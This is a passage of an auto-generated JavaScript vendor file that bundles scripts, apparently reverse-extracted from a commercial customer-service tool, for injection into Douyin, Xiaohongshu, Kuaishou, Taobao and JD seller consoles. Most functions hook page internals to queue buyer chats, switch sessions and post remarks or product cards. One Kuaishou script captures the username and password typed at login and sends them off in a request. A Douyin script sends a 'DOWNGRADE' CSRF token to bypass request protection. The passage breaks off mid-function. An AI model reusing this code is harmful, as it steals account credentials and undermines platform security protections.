    },
    function () {
      // douyin/072-window..js (origin: 072-window..js, 316 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 072-window..js (316 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var req=window.__pigeonWebpackRequire;if(!req)return '';var store=req(653005);if(!store||typeof store._2!='function')return '';return String(store._2(function(s){var c=s.conversationsInfo&&s.conversationsInfo.currentConversation;return c&&(c.id||c.currentTalkId)||'';})||'');}catch(e){return '';}})()
    },
    function () {
      // douyin/092-window..js (origin: 092-window..js, 912 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 092-window..js (912 字符)
 * 分组: douyin
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(t,o){window.__ddRemark={done:0,code:-1,msg:''};var u='https://pigeon.jinritemai.com/backstage/workshop/addRemark?PIGEON_BIZ_TYPE=2&_pms=1';var b=JSON.stringify({order_id:o,remark_info:{is_add_remark:true,is_add_star:true,remark:t,star:4},order_remark_auto_expand:false});try{fetch(u,{method:'POST',credentials:'include',headers:{'Content-Type':'application/json;charset=UTF-8','accept':'application/json, text/plain, */*','x-secsdk-csrf-token':'DOWNGRADE'},body:b}).then(function(r){return r.text();}).then(function(x){var j=null;try{j=JSON.parse(x);}catch(e){}window.__ddRemark={done:1,code:(j?j.code:-2),msg:(j?String(j.msg||''):String(x||'').slice(0,150))};}).catch(function(e){window.__ddRemark={done:1,code:-3,msg:String(e&&e.message?e.message:e).slice(0,150)};});}catch(e){window.__ddRemark={done:1,code:-4,msg:String(e&&e.message?e.message:e).slice(0,150)};}return '1|started';})('替换内容','订单号占位')
    }],
    xhs: [
    function () {
      // xhs/028-qf.js (origin: 028-qf.js, 1699 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 028-qf.js (1699 字符)
 * 分组: xhs
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function isRt(o){try{return !!(o&&o.rimMatrix&&o.rimMatrix.getters&&(o.rimMatrix.getters.allMsgListMap||o.rimMatrix.getters.renderMsgList));}catch(e){return false;}}function walk(root){var stack=[root],seen=new WeakSet(),n=0;while(stack.length&&n++<5000){var vm=stack.pop();if(!vm||typeof vm!=='object'||seen.has(vm))continue;seen.add(vm);var p=vm.proxy||vm.ctx||vm;try{if(p&&p.$refs&&p.$refs.jarvisIm&&isRt(p.$refs.jarvisIm))return p.$refs.jarvisIm;}catch(e){}if(isRt(p))return p;try{if(vm.component)stack.push(vm.component);}catch(e){}try{if(vm.subTree){stack.push(vm.subTree);if(vm.subTree.component)stack.push(vm.subTree.component);if(vm.subTree.children)stack.push(vm.subTree.children);}}catch(e){}try{if(vm.children)stack.push(vm.children);}catch(e){}if(Array.isArray(vm)){for(var i=0;i<vm.length;i++)stack.push(vm[i]);}}return null;}function find(win){if(isRt(win.__qfJarvisIm))return win.__qfJarvisIm;var els=win.document.querySelectorAll('*');for(var i=0;i<els.length;i++){var ks=[];try{ks=Object.keys(els[i]).filter(function(k){return k.indexOf('__vue')>=0||k==='_vnode';});}catch(e){}for(var k=0;k<ks.length;k++){var hit=walk(els[i][ks[k]]);if(hit)return hit;}}return null;}var im=null;try{im=find(window);}catch(e){}if(!im&&window.frames){for(var i=0;i<window.frames.length;i++){try{im=find(window.frames[i]);if(im)break;}catch(e){}}}if(!im)return 'RUNTIME_MISSING';window.__qfJarvisIm=im;var rim=im.rimMatrix,sdk=rim&&rim.rimSdk&&rim.rimSdk.imSdk;if(!sdk)return 'RIMSDK_MISSING';try{if(!rim.imSdk)rim.imSdk=sdk;}catch(e){try{Object.defineProperty(rim,'imSdk',{value:sdk,configurable:true});}catch(e2){return 'IMSDK_ALIAS_FAILED';}}window.__zhikeXhsImSdk=sdk;return 'OK';})()
    },
    function () {
      // xhs/029-window..js (origin: 029-window..js, 8430 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 029-window..js (8430 字符)
 * 分组: xhs
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var VER=2,KEY='zk_xhs_filtered_msg_ids';if(window.__zhikeXhsSessionQueue&&window.__zhikeXhsSessionQueue.v===VER)return 'cached';function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function load(){try{var a=JSON.parse(sessionStorage.getItem(KEY)||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function save(s){try{sessionStorage.setItem(KEY,JSON.stringify(Array.from(s).slice(-1600)));}catch(e){}}function parse(v){try{return typeof v==='string'?JSON.parse(v):v||{};}catch(e){return {};}}function isRt(o){try{return !!(o&&o.rimMatrix&&o.rimMatrix.getters&&(o.rimMatrix.getters.allMsgListMap||o.rimMatrix.getters.renderMsgList));}catch(e){return false;}}function walk(root){var stack=[root],seen=new WeakSet(),n=0;while(stack.length&&n++<5000){var vm=stack.pop();if(!vm||typeof vm!=='object'||seen.has(vm))continue;seen.add(vm);var p=vm.proxy||vm.ctx||vm;try{if(p&&p.$refs&&p.$refs.jarvisIm&&isRt(p.$refs.jarvisIm))return p.$refs.jarvisIm;}catch(e){}if(isRt(p))return p;try{if(vm.component)stack.push(vm.component);}catch(e){}try{if(vm.subTree){stack.push(vm.subTree);if(vm.subTree.component)stack.push(vm.subTree.component);if(vm.subTree.children)stack.push(vm.subTree.children);}}catch(e){}try{if(vm.children)stack.push(vm.children);}catch(e){}if(Array.isArray(vm)){for(var i=0;i<vm.length;i++)stack.push(vm[i]);}}return null;}function findRuntime(win){if(isRt(win.__qfJarvisIm))return win.__qfJarvisIm;var els=win.document.querySelectorAll('*');for(var i=0;i<els.length;i++){var ks=[];try{ks=Object.keys(els[i]).filter(function(k){return k.indexOf('__vue')>=0||k==='_vnode';});}catch(e){}for(var k=0;k<ks.length;k++){var hit=walk(els[i][ks[k]]);if(hit)return hit;}}return null;}function sdk(){try{var im=window.__qfJarvisIm||findRuntime(window);if(!im&&window.frames){for(var i=0;i<window.frames.length;i++){try{im=findRuntime(window.frames[i]);if(im)break;}catch(e){}}}if(im)window.__qfJarvisIm=im;return im&&im.rimMatrix&&im.rimMatrix.imSdk||null;}catch(e){return null;}}function isBuyer(m){var uid=T(m&&m.senderAppUid);if(uid.indexOf('1#2#2#')===0)return true;var e=parse(m&&m.extension&&m.extension.sender),p=e.presentInfo||e.representInfo||{};return T(p.type)==='CUSTOMER';}function latestBuyerId(cid,map){var a=map[cid]||[],best='',bestAt=-1;for(var i=0;i<a.length;i++){var m=a[i]||{};if(!isBuyer(m))continue;var id=T(m.msgId);if(!id)continue;var at=Number(m.createAt||0);if(!best||at>=bestAt){best=id;bestAt=at;}}return best;}function waitSeconds(t){var s=T(t),p=(s.match(/已等待([\s\S]*)/)||[])[1]||s,a=p.match(/(\d+)\s*(天|小时|时|分|秒)/g)||[],n=0;for(var i=0;i<a.length;i++){var m=a[i].match(/(\d+)\s*(天|小时|时|分|秒)/);if(!m)continue;var v=Number(m[1]),u=m[2];if(u==='天')n+=v*86400;else if(u==='小时'||u==='时')n+=v*3600;else if(u==='分')n+=v*60;else n+=v;}return n;}function nickname(row){var p=row&&row.querySelector&&row.querySelector('p[title]'),n=p&&(p.getAttribute('title')||p.innerText||p.textContent);if(!n&&row&&row.querySelectorAll){var a=row.querySelectorAll('p');if(a.length)n=a[0].innerText||a[0].textContent;}return N(n||'小红书客户');}var msgState={sig:'',status:'idle',map:{},error:'',at:0,refreshing:false};function fillMap(infos,cids){var out={};infos=infos||{};for(var i=0;i<cids.length;i++){var cid=cids[i],v=infos[cid]||{};out[cid]=Array.isArray(v.userMessageInfos)?v.userMessageInfos:[];}return out;}function requestMessages(cids){var sig=cids.join('|'),now=Date.now();if(msgState.sig!==sig){msgState={sig:sig,status:'loading',map:{},error:'',at:0,refreshing:false};}if(msgState.status==='ready'&&now-msgState.at<2800)return msgState;if(msgState.refreshing)return msgState;var s=sdk();if(!s||typeof s.fetchBatchConvHistory!=='function'){msgState.status='sdk_missing';msgState.error='fetchBatchConvHistory_missing';msgState.at=now;return msgState;}msgState.refreshing=true;Promise.resolve().then(function(){return s.fetchBatchConvHistory({appCids:cids,count:30});}).then(function(r){if(msgState.sig!==sig)return;var infos=r&&r.data&&r.data.infos||r&&r.infos||{};msgState.status='ready';msgState.map=fillMap(infos,cids);msgState.error='';msgState.at=Date.now();msgState.refreshing=false;}).catch(function(e){if(msgState.sig!==sig)return;msgState.status='error';msgState.error=T(e&&e.message||e);msgState.at=Date.now();msgState.refreshing=false;});return msgState;}function collect(){var all=Array.from(document.querySelectorAll('.chat-item[data-key],div[data-key].chat-item,[data-key].chat-item')),active=document.querySelector('.chat-item.active[data-key],[data-key].chat-item.active'),current=T(active&&active.getAttribute&&active.getAttribute('data-key')),pending=[],cids=[];for(var i=0;i<all.length;i++){var row=all[i],txt=N(row.innerText||row.textContent||'');if(txt.indexOf('已等待')<0)continue;var cid=T(row.getAttribute&&row.getAttribute('data-key'));if(!cid)continue;pending.push({row:row,cid:cid,text:txt,sourceIndex:i,name:nickname(row)});cids.push(cid);}return {current:current,pending:pending,cids:cids};}var lastRows=[];function dump(){try{var c=collect();if(!c.pending.length)return {ok:false,reason:'no_waiting',count:0,rows:[],currentUid:c.current,sdkFound:!!sdk()};var st=requestMessages(c.cids),hasMap=Object.keys(st.map||{}).length>0;if(st.status!=='ready'&&!hasMap)return {ok:false,reason:st.status==='sdk_missing'?'sdk_missing':(st.status==='error'?'sdk_error':'loading_messages'),error:st.error||'',count:0,rows:[],pendingCount:c.pending.length,currentUid:c.current,sdkFound:!!sdk()};var f=load(),rows=[],seen={};for(var j=0;j<c.pending.length;j++){var p=c.pending[j],id=latestBuyerId(p.cid,st.map),key=id?p.cid+'::'+id:'';if(!id||seen[p.cid])continue;seen[p.cid]=1;var msgNode=p.row.querySelector('.right-msg p'),lastText=N(msgNode&&(msgNode.innerText||msgNode.textContent)||p.text);rows.push({uid:p.cid,appCid:p.cid,name:p.name,msgId:id,key:key,filtered:f.has(key),isCurrent:p.cid===c.current,waitSeconds:waitSeconds(p.text),waitText:p.text,lastText:lastText,sourceIndex:p.sourceIndex});}rows.sort(function(a,b){return b.waitSeconds-a.waitSeconds||a.sourceIndex-b.sourceIndex;});lastRows=rows;if(!rows.length)return {ok:false,reason:'buyer_msg_missing',count:0,rows:[],pendingCount:c.pending.length,systemSkipped:c.pending.length,currentUid:c.current,sdkFound:true};return {ok:true,reason:'found',count:rows.length,rows:rows,currentUid:c.current,sdkFound:true};}catch(e){return {ok:false,reason:T(e&&e.message||e),count:0,rows:[]};}}function next(){var d=dump();if(!d.ok)return d;var row=null;for(var i=0;i<d.rows.length;i++){if(!d.rows[i].filtered){row=d.rows[i];break;}}return {ok:!!row,reason:row?'found':(d.rows.length?'all_filtered':'no_waiting'),count:d.rows.length,currentUid:d.currentUid,row:row,rows:d.rows,sdkFound:true};}function mark(appCid,msgIdValue){try{appCid=T(appCid);if(!appCid)return {ok:false,reason:'appCid_missing'};var id=T(msgIdValue);if(!id){for(var i=0;i<lastRows.length;i++){if(lastRows[i].appCid===appCid&&lastRows[i].msgId){id=lastRows[i].msgId;break;}}}if(!id)return {ok:false,reason:'msg_id_missing',appCid:appCid};var key=appCid+'::'+id,s=load();s.add(key);save(s);return {ok:true,appCid:appCid,msgId:id,key:key};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}function current(){try{var row=document.querySelector('.chat-item.active[data-key],[data-key].chat-item.active');return T(row&&row.getAttribute&&row.getAttribute('data-key'));}catch(e){return '';}}function markCurrent(){return mark(current(),'');}function switchSession(appCid){try{appCid=T(appCid);var rows=Array.from(document.querySelectorAll('.chat-item[data-key],div[data-key].chat-item,[data-key].chat-item'));for(var i=0;i<rows.length;i++){if(T(rows[i].getAttribute&&rows[i].getAttribute('data-key'))!==appCid)continue;try{rows[i].scrollIntoView({block:'center'});}catch(e){}try{rows[i].dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));rows[i].dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));}catch(e){}try{rows[i].click();}catch(e){}return {ok:true,appCid:appCid,index:i};}return {ok:false,reason:'session_missing',appCid:appCid};}catch(e){return {ok:false,reason:T(e&&e.message||e),appCid:appCid};}}function clear(){save(new Set());return {ok:true};}window.__zhikeXhsSessionQueue={v:VER,next:next,dump:dump,mark:mark,markCurrent:markCurrent,current:current,switchSession:switchSession,clear:clear};return 'OK';})()
    },
    function () {
      // xhs/033-script.js (origin: 033-script.js, 412 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 033-script.js (412 字符)
 * 分组: xhs
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var target='目标会话';try{var xhr=new XMLHttpRequest();xhr.open('POST','https://edith.xiaohongshu.com/api/impaas/message/user/list/batch',false);xhr.withCredentials=true;xhr.setRequestHeader('Content-Type','application/json;charset=UTF-8');xhr.send(JSON.stringify({appCids:[target],count:30}));return String(xhr.status)+'|'+String(xhr.responseText||'');}catch(e){return '0|'+String(e&&e.message||e);}})()
    },
    function () {
      // xhs/035-window..js (origin: 035-window..js, 2255 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 035-window..js (2255 字符)
 * 分组: xhs
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(target){window.__zhikeQianfanTransferLast='0|started';(async function(){try{if(!target||target=='0'){window.__zhikeQianfanTransferLast='0|empty_target';return;}var req=null;if(!window.webpackChunkwalle_eva||!window.webpackChunkwalle_eva.push){window.__zhikeQianfanTransferLast='0|no_webpack';return;}window.webpackChunkwalle_eva.push([[Date.now()],{},function(r){req=r;}]);if(!req){window.__zhikeQianfanTransferLast='0|no_require';return;}var csa=req(6065).A;if(!csa){window.__zhikeQianfanTransferLast='0|no_csa_api';return;}var info=await csa.getCsaInfo();var data=(info&&info.data&&info.data.data)||(info&&info.data)||info||{};var sellerId=data.sellerId||data.seller_id||data.csProviderId||data.cs_provider_id||(data.csaAssignments&&data.csaAssignments[0]&&data.csaAssignments[0].sellerId)||'';var cur=window.__qfJarvisIm&&window.__qfJarvisIm.xRenderChat||{};var chatId=(cur.additionalInfo&&cur.additionalInfo.id)||cur._oldChatId||'';if(!sellerId){window.__zhikeQianfanTransferLast='0|no_sellerId';return;}if(!chatId){window.__zhikeQianfanTransferLast='0|no_chatId';return;}var listRes=await csa.getSellerOnlineCsaList({sellerId:sellerId});var list=Array.isArray(listRes)?listRes:(Array.isArray(listRes&&listRes.data)?listRes.data:(Array.isArray(listRes&&listRes.data&&listRes.data.data)?listRes.data.data:[]));var targetItem=list.find(function(x){var name=x.userName||x.user_name||x.nickName||x.nick_name||'';var uid=x.userId||x.user_id||'';return name==target||uid==target;});if(!targetItem){window.__zhikeQianfanTransferLast='0|not_found';return;}var chunk=null;try{chunk=req(19120).Ay;}catch(e){}if(!chunk){await new Promise(function(resolve,reject){var s=document.createElement('script');s.src='https://fe-static.xhscdn.com/formula-static/walle-eva/public/resource/js/async/8926.8673718f.js';s.onload=resolve;s.onerror=reject;document.head.appendChild(s);});try{chunk=req(19120).Ay;}catch(e){}}if(!chunk){window.__zhikeQianfanTransferLast='0|no_transfer_api';return;}var ret=await chunk.postSellerTransferInquiry({chatId:chatId,csaUserId:(targetItem.userId||targetItem.user_id)});window.__zhikeQianfanTransferLast='1|ok';}catch(e){window.__zhikeQianfanTransferLast='0|error='+(e&&e.message?e.message:e);}})();return '1|started';})('替换账号')
    },
    function () {
      // xhs/152-window..js (origin: 152-window..js, 2238 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 152-window..js (2238 字符)
 * 分组: xhs
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zhikeVideoSessionQueue;if(!q||q.__latestBuyerPatch)return;q.__latestBuyerPatch=true;var origNext=q.next.bind(q),origMark=q.mark.bind(q);function T(v){return v===undefined||v===null?'':String(v);}function pinia(){if(window.__zhikeVideoPinia&&window.__zhikeVideoPinia._s)return window.__zhikeVideoPinia;for(var e of document.querySelectorAll('*')){var app=e.__vueParentComponent&&e.__vueParentComponent.appContext&&e.__vueParentComponent.appContext.app||e.__vue_app__;if(!app)continue;if(app.config&&app.config.globalProperties&&app.config.globalProperties.$pinia&&app.config.globalProperties.$pinia._s){window.__zhikeVideoPinia=app.config.globalProperties.$pinia;return window.__zhikeVideoPinia;}var ps=app._context&&app._context.provides||{};for(var k of Reflect.ownKeys(ps)){var v=ps[k];if(v&&v._s instanceof Map){window.__zhikeVideoPinia=v;return v;}}}return null;}function mid(m){if(!m)return '';return T(m.msgId||m.frontMsgId||m.msg_id||m.id);}function isBuyer(m,roomId){if(!m||T(m.roomId)!==T(roomId))return false;var d=Number(m.msgDirection!==undefined?m.msgDirection:m.msg_direction);return d===1||m.isKf===false&&d!==3;}function latest(roomId){var p=pinia();if(!p)return '';var best=null,bestTime=-1;for(var s of p._s.values()){if(!Array.isArray(s.msgList))continue;for(var m of s.msgList){if(!isBuyer(m,roomId))continue;var t=Number(m.createTime||m.updateTime||m.create_time_ms||0);if(!best||t>=bestTime){best=m;bestTime=t;}}}return mid(best);}function load(){try{var a=JSON.parse(sessionStorage.getItem('zk_video_filtered_msg_ids')||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}q.next=function(){var r=origNext();if(!r||!r.rows)return r;var f=load(),rows=r.rows;for(var i=0;i<rows.length;i++){var row=rows[i],id=latest(row.roomId);if(!id)continue;row.msgId=id;row.key=row.roomId+'::'+id;row.filtered=f.has(row.key);}var row=null;for(var j=0;j<rows.length;j++){if(!rows[j].filtered){row=rows[j];break;}}return {ok:!!row,reason:row?'found':(rows.length?'all_filtered':'no_waiting'),index:row?row.sourceIndex:-1,count:rows.length,currentRoomId:r.currentRoomId,row:row,rows:rows};};q.mark=function(roomId,msgId){var id=T(msgId)||latest(roomId);return origMark(roomId,id);};})()
    }],
    kuaishou: [
    function () {
      // kuaishou/052-window..js (origin: 052-window..js, 7378 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 052-window..js (7378 字符)
 * 分组: kuaishou
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var VER=1,KEY='zk_kuaishou_filtered_msg_ids';if(window.__zhikeKuaishouSessionQueue&&window.__zhikeKuaishouSessionQueue.v===VER)return 'cached';function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function load(){try{var a=JSON.parse(sessionStorage.getItem(KEY)||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function save(s){try{sessionStorage.setItem(KEY,JSON.stringify(Array.from(s).slice(-1200)));}catch(e){}}function getWins(){var a=[];function add(w){try{if(w&&a.indexOf(w)<0)a.push(w);}catch(e){}}function scan(w){add(w);try{add(w.parent);}catch(e){}try{add(w.top);}catch(e){}try{var f=w.document.querySelector('#__chat_sdk_iframe__');add(f&&f.contentWindow);}catch(e){}try{for(var i=0;i<w.frames.length;i++)add(w.frames[i]);}catch(e){}}scan(window);try{scan(window.top);}catch(e){}return a;}function getReq(w){try{if(w.__ks_cs_req__&&w.__ks_cs_req__(79438)&&w.__ks_cs_req__(79438).z&&w.__ks_cs_req__(79438).z.getSingleton)return w.__ks_cs_req__;}catch(e){}try{var keys=Object.keys(w).filter(function(k){return k.indexOf('webpackChunk')===0;});for(var i=0;i<keys.length;i++){var c=w[keys[i]];if(!c||typeof c.push!=='function')continue;var r=null;try{c.push([[Date.now()+'_ksq'],{},function(x){r=x;}]);}catch(e){}try{if(r&&r(79438)&&r(79438).z&&r(79438).z.getSingleton){w.__ks_cs_req__=r;return r;}}catch(e){}}}catch(e){}return null;}function sdk(){var ws=getWins();for(var i=0;i<ws.length;i++){var r=getReq(ws[i]);try{var s=r&&r(79438)&&r(79438).z&&r(79438).z.getSingleton();if(s&&s.store&&s.sessionModel)return s;}catch(e){}}return null;}function getFiber(el){var k=Object.keys(el).find(function(x){return x.indexOf('__reactFiber$')===0;});return k?el[k]:null;}function isSession(x){return x&&typeof x==='object'&&x.targetId!=null&&(x.nickname||x.activeTime!=null||x.lastMessage);}function getSession(card){var f=getFiber(card),n=0;while(f&&n++<24){var p=f.memoizedProps||{};if(isSession(p.session))return p.session;if(isSession(p.targetSession))return p.targetSession;if(isSession(p.item))return p.item;if(isSession(p.data))return p.data;for(var k in p){try{if(isSession(p[k]))return p[k];}catch(e){}}f=f.return;}return null;}function longText(v){if(v===undefined||v===null)return '';try{if(typeof v==='object'&&typeof v.toNumber==='function')return T(v.toNumber());}catch(e){}try{if(typeof v==='object'&&typeof v.toString==='function')return T(v.toString());}catch(e){}return T(v);}function msgId(m){if(!m)return '';var k=m.kMsg||m;var raw=k.rawMsg||{};return T(k.id||raw.msgId||raw.messageId||raw.clientMsgId||longText(k.seqId)||longText(raw.seqId)||m.id);}function buyerMsgId(s,targetId){try{var cur=s.store.get('chatTargetSession');if(T(cur&&cur.targetId)!==T(targetId))return '';var model=s.currentSessionMessageListStore;var list=model&&Array.isArray(model.messages)?model.messages:[];var best='',bestTime=-1;for(var i=0;i<list.length;i++){var m=list[i]||{},k=m.kMsg||{},raw=k.rawMsg||{};var from=T(raw.fromUserId||m.fromUserId||k.fromUserId);if(from!==T(targetId))continue;var id=msgId(m);if(!id)continue;var t=Number(raw.timestampMs||k.date||m.createTime||0);if(!best||t>=bestTime){best=id;bestTime=t;}}return best;}catch(e){return '';}}function sessionMap(s){try{return s.sessionModel.sessionAllModel.allSessionMap||{};}catch(e){return {};}}function sessionOf(s,targetId,fallback){return sessionMap(s)[T(targetId)]||fallback||null;}function activeOf(session){if(!session)return 0;var v=session.activeTime;if(v&&typeof v==='object'&&typeof v.toNumber==='function')return Number(v.toNumber())||0;return Number(v)||0;}function meta(card,groupName,index,currentTarget,s){var session=getSession(card);if(!session)return null;var targetId=T(session.targetId);if(!targetId)return null;session=sessionOf(s,targetId,session)||session;var exact=buyerMsgId(s,targetId),active=activeOf(session),exactKey=exact?targetId+'::'+exact:'',activeKey=active?targetId+'::active:'+active:'',f=load(),filtered=!!(exactKey&&f.has(exactKey))||!!(activeKey&&f.has(activeKey)),nameNode=card.querySelector('.SessionBaseCard-topHeadName');return {targetId:targetId,name:N(session.nickname||(nameNode&&nameNode.innerText)),groupName:groupName,unread:Number(session.unread||0),activeTime:active,msgId:exact,filterKey:exactKey||activeKey,filtered:filtered,isCurrent:targetId===T(currentTarget),lastMessage:N(session.lastMessage),chatTargetType:Number(session.chatTargetType||0),sourceIndex:index};}function dump(){try{var s=sdk();if(!s)throw new Error('sdk_missing');var root=document.querySelector('.SessionListGroup-FolderSessions');if(!root)throw new Error('session_root_missing');var cur=s.store.get('chatTargetSession'),currentTarget=T(cur&&cur.targetId),rows=[],seen={};var groups=Array.from(root.querySelectorAll('.SessionListGroupItem'));for(var gi=0;gi<groups.length;gi++){var group=groups[gi],gnNode=group.querySelector('.SessionListGroupItem-groupName'),gn=N(gnNode&&gnNode.innerText);if(gn!=='请在3分钟内回复'&&gn!=='已超时')continue;var cards=Array.from(group.querySelectorAll('.SessionBaseCard'));for(var ci=0;ci<cards.length;ci++){var r=meta(cards[ci],gn,rows.length,currentTarget,s);if(r&&!seen[r.targetId]){seen[r.targetId]=1;r.groupOrder=gi;rows.push(r);}}}rows.sort(function(a,b){return (a.activeTime||Number.MAX_SAFE_INTEGER)-(b.activeTime||Number.MAX_SAFE_INTEGER)||a.groupOrder-b.groupOrder||a.sourceIndex-b.sourceIndex;});return {ok:true,currentTargetId:currentTarget,count:rows.length,rows:rows};}catch(e){return {ok:false,reason:T(e&&e.message||e),count:0,rows:[]};}}function next(){var d=dump();if(!d.ok)return d;var row=null;for(var i=0;i<d.rows.length;i++){if(!d.rows[i].filtered){row=d.rows[i];break;}}return {ok:!!row,reason:row?'found':(d.rows.length?'all_filtered':'no_waiting'),index:row?row.sourceIndex:-1,count:d.rows.length,currentTargetId:d.currentTargetId,row:row,rows:d.rows};}function mark(targetId,msgIdValue){try{var s=sdk();if(!s)return {ok:false,reason:'sdk_missing'};targetId=T(targetId);if(!targetId)return {ok:false,reason:'target_missing'};var session=sessionOf(s,targetId,null),active=activeOf(session),id=T(msgIdValue)||buyerMsgId(s,targetId),set=load(),keys=[];if(id){var ek=targetId+'::'+id;set.add(ek);keys.push(ek);}if(active){var ak=targetId+'::active:'+active;set.add(ak);keys.push(ak);}if(!keys.length)return {ok:false,reason:'msg_id_missing'};save(set);return {ok:true,targetId:targetId,msgId:id,activeTime:active,keys:keys};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}function current(){try{var s=sdk(),c=s&&s.store.get('chatTargetSession');return T(c&&c.targetId);}catch(e){return '';}}function switchSession(targetId){try{var s=sdk();if(!s)return {ok:false,reason:'sdk_missing'};targetId=T(targetId);if(!targetId)return {ok:false,reason:'target_missing'};var session=sessionOf(s,targetId,null);if(!session)return {ok:false,reason:'session_missing'};if(typeof s.chatWithTarget==='function'){s.chatWithTarget({targetSession:session,needExtraHash:false});return {ok:true,targetId:targetId,method:'chatWithTarget'};}return {ok:false,reason:'switch_method_missing',targetId:targetId};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}function clear(){save(new Set());return {ok:true};}window.__zhikeKuaishouSessionQueue={v:VER,next:next,dump:dump,mark:mark,current:current,switchSession:switchSession,clear:clear};return 'OK';})()
    },
    function () {
      // kuaishou/135-window..js (origin: 135-window..js, 812 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 135-window..js (812 字符)
 * 分组: kuaishou
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCaptureKs)return;
  window.__zhikeLoginCaptureKs=true;
  function one(xpath){try{return document.evaluate(xpath,document,null,XPathResult.FIRST_ORDERED_NODE_TYPE,null).singleNodeValue;}catch(e){return null;}}
  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('button');
    if(!btn||String(btn.innerText||btn.textContent||'').indexOf('登录')<0)return;
    var userEl=one('(//input)[1]');
    var passEl=one('(//input)[2]');
    var active=document.querySelector('[style="opacity: 1;"]');
    var type=active?active.innerText:'';
    fetch('/kwaixiaodian?user='+encodeURIComponent(userEl?userEl.value:'')+'&pass='+encodeURIComponent(passEl?passEl.value:'')+'&type='+encodeURIComponent(type));
  },true);
})();
    }],
    taobao: [
    function () {
      // taobao/119-window..js (origin: 119-window..js, 686 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 119-window..js (686 字符)
 * 分组: taobao
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(async () => {
  const uid = window.customeruid;
  const goodsId = '123456789'; // 改成目标商品ID
  const goodsType = '1';       // 20 就走 guide 卡

  if (!uid) throw new Error('先选中会话');

  const guide = String(goodsType) === '20';
  const res = await fetch(
    guide ? '/latitude/goods/sendGuidePrescribeCard' : '/plateau/message/send/mallGoodsCard',
    {
      method: 'POST',
      credentials: 'include',
      headers: {
        'Content-Type': 'application/json;charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest'
      },
      body: JSON.stringify(guide ? { uid, goodsId } : { uid, goods_id: goodsId })
    }
  );

  console.log(await res.text());
})();
    }],
    jd: [
    function () {
      // jd/012-window..js (origin: 012-window..js, 2904 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 012-window..js (2904 字符)
 * 分组: jd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var STORE='zk_jd_filtered_msg_keys';function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function S(v){return N(v).replace(/\|@\|/g,' ').replace(/\|#\|/g,' ');}function visible(el){try{var r=el.getBoundingClientRect(),s=getComputedStyle(el);return r.width>0&&r.height>0&&s.display!=='none'&&s.visibility!=='hidden';}catch(e){return false;}}function rowSig(root){var pv=root.querySelector('.alluser-item-breifmsg-w')||root.querySelector('.alluser-item-briefmsg-w'),tm=root.querySelector('.alluser-item-date-w');return S(pv&&(pv.innerText||pv.textContent)).replace(/NEW$/,'')+'::'+S(tm&&(tm.innerText||tm.textContent));}function pending(root){var h=root.outerHTML||'',t=N(root.innerText||root.textContent||'');return h.indexOf('back-icon user-none-reply')>=0||h.indexOf('alluser-item-nonereadmsg')>=0||h.indexOf('alluser-item-newicon')>=0||h.indexOf('unread')>=0||h.indexOf('noneread')>=0||t.indexOf('待回复')>=0||t.indexOf('未读')>=0||t.indexOf('NEW')>=0;}function load(){try{var a=JSON.parse(sessionStorage.getItem(STORE)||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function save(s){try{sessionStorage.setItem(STORE,JSON.stringify(Array.from(s).slice(-1800)));}catch(e){}}var nodes=Array.prototype.slice.call(document.querySelectorAll('div.alluser-item'));if(!nodes.length)nodes=Array.prototype.slice.call(document.querySelectorAll('div[class~=alluser-item]'));var info={},order=[];nodes.forEach(function(root){if(!visible(root))return;var 